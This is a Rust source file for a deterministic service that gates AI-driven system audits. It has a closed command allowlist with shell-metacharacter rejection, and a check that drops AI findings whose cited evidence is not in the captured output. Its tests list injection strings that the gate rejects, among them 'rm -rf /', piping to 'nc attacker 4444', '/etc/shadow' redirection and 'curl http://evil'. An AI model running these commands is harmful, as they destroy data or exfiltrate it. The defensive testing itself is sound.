//! Saptrishi Rust Guardian
//!
//! Two deterministic gates that sit in front of every audit:
//!
//! 1. `POST /pre-check`  - a strict, closed allowlist command firewall.
//!    Only read-only audit commands are accepted. Any chaining, piping,
//!    redirection, substitution or quoting is rejected before a shell is
//!    ever involved.
//! 2. `POST /verify`     - the Pramana gate. An AI claim survives only when
//!    its `pramana` (evidence) is non-empty and appears verbatim inside the
//!    captured stdout (case-insensitive, trimmed). Everything else is
//!    counted as a dropped hallucination.
//!
//! The service is intentionally dependency-light and deterministic: there is
//! no model, no network call and no randomness in either decision path.

use axum::{
    extract::Json,
    http::StatusCode,
    response::{IntoResponse, Response},
    routing::{get, post},
    Router,
};
use serde::{Deserialize, Serialize};
use std::net::SocketAddr;
use tokio::net::TcpListener;

/// The complete universe of commands this service will ever allow.
/// Anything not present here after whitespace normalisation is rejected.
const ALLOWED_COMMANDS: &[&str] = &[
    "uname -a",
    "ip a",
    "ss -tulpn",
    "df -h",
    "uptime",
    "whoami",
    "nmap -F 127.0.0.1",
];

/// Shell metacharacters that would let a caller escape the allowlist.
/// Ordered longest-first so the most specific message wins.
const FORBIDDEN_PATTERNS: &[(&str, &str)] = &[
    ("&&", "chaining operator '&&'"),
    ("||", "chaining operator '||'"),
    ("$(", "command substitution '$('"),
    ("\n", "newline"),
    ("\r", "carriage return"),
    (";", "command separator ';'"),
    ("|", "pipe '|'"),
    (">", "output redirection '>'"),
    ("<", "input redirection '<'"),
    ("`", "backtick command substitution"),
    ("&", "background operator '&'"),
    ("\\", "escape character '\\'"),
    ("\"", "double quote"),
    ("'", "single quote"),
];

const SERVICE_NAME: &str = "rust-guardian";
const SERVICE_VERSION: &str = env!("CARGO_PKG_VERSION");

// ---------------------------------------------------------------------------
// Wire types
// ---------------------------------------------------------------------------

#[derive(Debug, Deserialize)]
struct PreCheckRequest {
    command: String,
}

#[derive(Debug, Serialize)]
struct PreCheckResponse {
    allowed: bool,
    #[serde(skip_serializing_if = "Option::is_none")]
    reason: Option<String>,
}

#[derive(Debug, Clone, Deserialize)]
struct AiFinding {
    #[serde(default)]
    claim: String,
    #[serde(default)]
    pramana: String,
}

#[derive(Debug, Deserialize)]
struct VerifyRequest {
    #[serde(default)]
    raw_stdout: String,
    #[serde(default)]
    ai_findings: Vec<AiFinding>,
}

#[derive(Debug, Serialize)]
struct VerifiedFinding {
    claim: String,
    pramana: String,
}

#[derive(Debug, Serialize)]
struct VerifyResponse {
    verified_findings: Vec<VerifiedFinding>,
    dropped_count: usize,
    total_received: usize,
    status: &'static str,
}

#[derive(Debug, Serialize)]
struct HealthResponse {
    status: &'static str,
    service: &'static str,
    version: &'static str,
    allowed_commands: usize,
}

// ---------------------------------------------------------------------------
// Deterministic policy
// ---------------------------------------------------------------------------

/// Collapse all runs of whitespace into single spaces and trim the ends.
/// This makes `"uname   -a"` equivalent to `"uname -a"` without ever invoking
/// a shell, while still refusing anything that is not an exact allowlist entry.
fn normalize(command: &str) -> String {
    command.split_whitespace().collect::<Vec<_>>().join(" ")
}

/// Returns `Ok(())` only for an exact, non-chained, read-only allowlist command.
fn is_command_allowed(raw: &str) -> Result<(), String> {
    if raw.trim().is_empty() {
        return Err("Rejected: command is empty".to_string());
    }

    for (pattern, label) in FORBIDDEN_PATTERNS {
        if raw.contains(pattern) {
            return Err(format!(
                "Rejected: command contains forbidden {} - chaining, piping, substitution and redirection are not allowed",
                label
            ));
        }
    }

    let normalized = normalize(raw);
    if ALLOWED_COMMANDS.iter().any(|allowed| *allowed == normalized) {
        Ok(())
    } else {
        Err(format!(
            "Rejected: '{}' is not in the read-only audit allowlist",
            normalized
        ))
    }
}

/// Closed-world verification. A finding is kept only when its pramana is
/// non-empty and is a verbatim (case-insensitive) substring of the captured
/// stdout. No fuzzy matching, no semantic similarity, no model in the loop.
fn verify_findings(raw_stdout: &str, findings: Vec<AiFinding>) -> VerifyResponse {
    let haystack = raw_stdout.to_lowercase();
    let total_received = findings.len();
    let mut verified_findings = Vec::new();
    let mut dropped_count = 0usize;

    for finding in findings {
        let pramana = finding.pramana.trim();

        let is_grounded = !pramana.is_empty()
            && !haystack.is_empty()
            && haystack.contains(&pramana.to_lowercase());

        if is_grounded {
            verified_findings.push(VerifiedFinding {
                claim: finding.claim.trim().to_string(),
                pramana: pramana.to_string(),
            });
        } else {
            dropped_count += 1;
        }
    }

    let status = if verified_findings.is_empty() {
        "INSUFFICIENT_EVIDENCE"
    } else {
        "VERIFIED"
    };

    VerifyResponse {
        verified_findings,
        dropped_count,
        total_received,
        status,
    }
}

// ---------------------------------------------------------------------------
// Handlers
// ---------------------------------------------------------------------------

async fn index() -> impl IntoResponse {
    Json(serde_json::json!({
        "service": SERVICE_NAME,
        "version": SERVICE_VERSION,
        "endpoints": ["/health", "/pre-check", "/verify"],
        "mode": "deterministic-closed-world"
    }))
}

async fn health() -> impl IntoResponse {
    Json(HealthResponse {
        status: "ok",
        service: SERVICE_NAME,
        version: SERVICE_VERSION,
        allowed_commands: ALLOWED_COMMANDS.len(),
    })
}

async fn pre_check(Json(payload): Json<PreCheckRequest>) -> Response {
    let (status, body) = match is_command_allowed(&payload.command) {
        Ok(()) => (
            StatusCode::OK,
            PreCheckResponse {
                allowed: true,
                reason: None,
            },
        ),
        Err(reason) => {
            eprintln!("[pre-check] blocked command={:?} reason={}", payload.command, reason);
            (
                StatusCode::OK,
                PreCheckResponse {
                    allowed: false,
                    reason: Some(reason),
                },
            )
        }
    };

    (status, Json(body)).into_response()
}

async fn verify(Json(payload): Json<VerifyRequest>) -> Response {
    let result = verify_findings(&payload.raw_stdout, payload.ai_findings);

    println!(
        "[verify] received={} verified={} dropped={} status={}",
        result.total_received,
        result.verified_findings.len(),
        result.dropped_count,
        result.status
    );

    (StatusCode::OK, Json(result)).into_response()
}

// ---------------------------------------------------------------------------
// Bootstrap
// ---------------------------------------------------------------------------

async fn shutdown_signal() {
    let ctrl_c = async {
        let _ = tokio::signal::ctrl_c().await;
    };

    #[cfg(unix)]
    let terminate = async {
        match tokio::signal::unix::signal(tokio::signal::unix::SignalKind::terminate()) {
            Ok(mut signal) => {
                signal.recv().await;
            }
            Err(_) => std::future::pending::<()>().await,
        }
    };

    #[cfg(not(unix))]
    let terminate = std::future::pending::<()>();

    tokio::select! {
        _ = ctrl_c => {},
        _ = terminate => {},
    }

    println!("[rust-guardian] shutdown signal received");
}

#[tokio::main]
async fn main() {
    let port: u16 = std::env::var("PORT")
        .ok()
        .and_then(|value| value.parse().ok())
        .unwrap_or(8001);

    let app = Router::new()
        .route("/", get(index))
        .route("/health", get(health))
        .route("/pre-check", post(pre_check))
        .route("/verify", post(verify));

    let addr = SocketAddr::from(([0, 0, 0, 0], port));
    let listener = match TcpListener::bind(addr).await {
        Ok(listener) => listener,
        Err(error) => {
            eprintln!("[rust-guardian] failed to bind {}: {}", addr, error);
            std::process::exit(1);
        }
    };

    println!(
        "[rust-guardian] v{} listening on http://{} ({} allowlisted commands)",
        SERVICE_VERSION,
        addr,
        ALLOWED_COMMANDS.len()
    );

    if let Err(error) = axum::serve(listener, app)
        .with_graceful_shutdown(shutdown_signal())
        .await
    {
        eprintln!("[rust-guardian] server error: {}", error);
        std::process::exit(1);
    }
}

// ---------------------------------------------------------------------------
// Tests - these are the contract, run with `cargo test`
// ---------------------------------------------------------------------------

#[cfg(test)]
mod tests {
    use super::*;

    fn finding(claim: &str, pramana: &str) -> AiFinding {
        AiFinding {
            claim: claim.to_string(),
            pramana: pramana.to_string(),
        }
    }

    #[test]
    fn every_allowlisted_command_passes() {
        for command in ALLOWED_COMMANDS {
            assert!(is_command_allowed(command).is_ok(), "{} should pass", command);
        }
    }

    #[test]
    fn whitespace_is_normalised() {
        assert!(is_command_allowed("  uname    -a  ").is_ok());
        assert!(is_command_allowed("nmap   -F   127.0.0.1").is_ok());
    }

    #[test]
    fn chaining_and_redirection_are_rejected() {
        let attacks = [
            "uname -a; rm -rf /",
            "uname -a && whoami",
            "uname -a || whoami",
            "uname -a | nc attacker 4444",
            "uname -a > /etc/passwd",
            "uname -a < /etc/shadow",
            "uname -a & whoami",
            "uname -a `id`",
            "uname -a $(id)",
            "uname -a\nwhoami",
            "uname -a \"quoted\"",
        ];
        for attack in attacks {
            assert!(
                is_command_allowed(attack).is_err(),
                "{} must be rejected",
                attack
            );
        }
    }

    #[test]
    fn unlisted_commands_are_rejected() {
        assert!(is_command_allowed("rm -rf /").is_err());
        assert!(is_command_allowed("curl http://evil").is_err());
        assert!(is_command_allowed("uname").is_err());
        assert!(is_command_allowed("nmap 192.168.1.1").is_err());
        assert!(is_command_allowed("").is_err());
        assert!(is_command_allowed("   ").is_err());
    }

    #[test]
    fn grounded_findings_survive() {
        let raw = "Linux host 6.1.0 #1 SMP x86_64 GNU/Linux\n";
        let result = verify_findings(
            raw,
            vec![
                finding("Kernel is 6.1.0", "6.1.0"),
                finding("Architecture is x86_64", "x86_64 GNU/Linux"),
            ],
        );
        assert_eq!(result.verified_findings.len(), 2);
        assert_eq!(result.dropped_count, 0);
        assert_eq!(result.status, "VERIFIED");
    }

    #[test]
    fn pramana_match_is_case_insensitive_and_trimmed() {
        let raw = "NAME=\"Ubuntu\"\nVERSION=\"24.04 LTS\"\n";
        let result = verify_findings(raw, vec![finding("Ubuntu 24.04", "  version=\"24.04 lts\"  ")]);
        assert_eq!(result.verified_findings.len(), 1);
        assert_eq!(result.verified_findings[0].pramana, "version=\"24.04 lts\"");
    }

    #[test]
    fn hallucinated_and_empty_pramana_are_dropped() {
        let raw = "tcp LISTEN 0 128 0.0.0.0:22 0.0.0.0:*\n";
        let result = verify_findings(
            raw,
            vec![
                finding("SSH is exposed to the internet", "0.0.0.0:2222"),
                finding("A firewall is active", ""),
                finding("Something is listening", "   "),
                finding("Port 22 is listening", "0.0.0.0:22"),
            ],
        );
        assert_eq!(result.verified_findings.len(), 1);
        assert_eq!(result.dropped_count, 3);
        assert_eq!(result.total_received, 4);
        assert_eq!(result.status, "VERIFIED");
    }

    #[test]
    fn empty_evidence_yields_insufficient_evidence() {
        let result = verify_findings("", vec![finding("Made up", "anything")]);
        assert!(result.verified_findings.is_empty());
        assert_eq!(result.dropped_count, 1);
        assert_eq!(result.status, "INSUFFICIENT_EVIDENCE");
    }

    #[test]
    fn no_findings_yields_insufficient_evidence() {
        let result = verify_findings("some output", vec![]);
        assert_eq!(result.total_received, 0);
        assert_eq!(result.dropped_count, 0);
        assert_eq!(result.status, "INSUFFICIENT_EVIDENCE");
    }
}
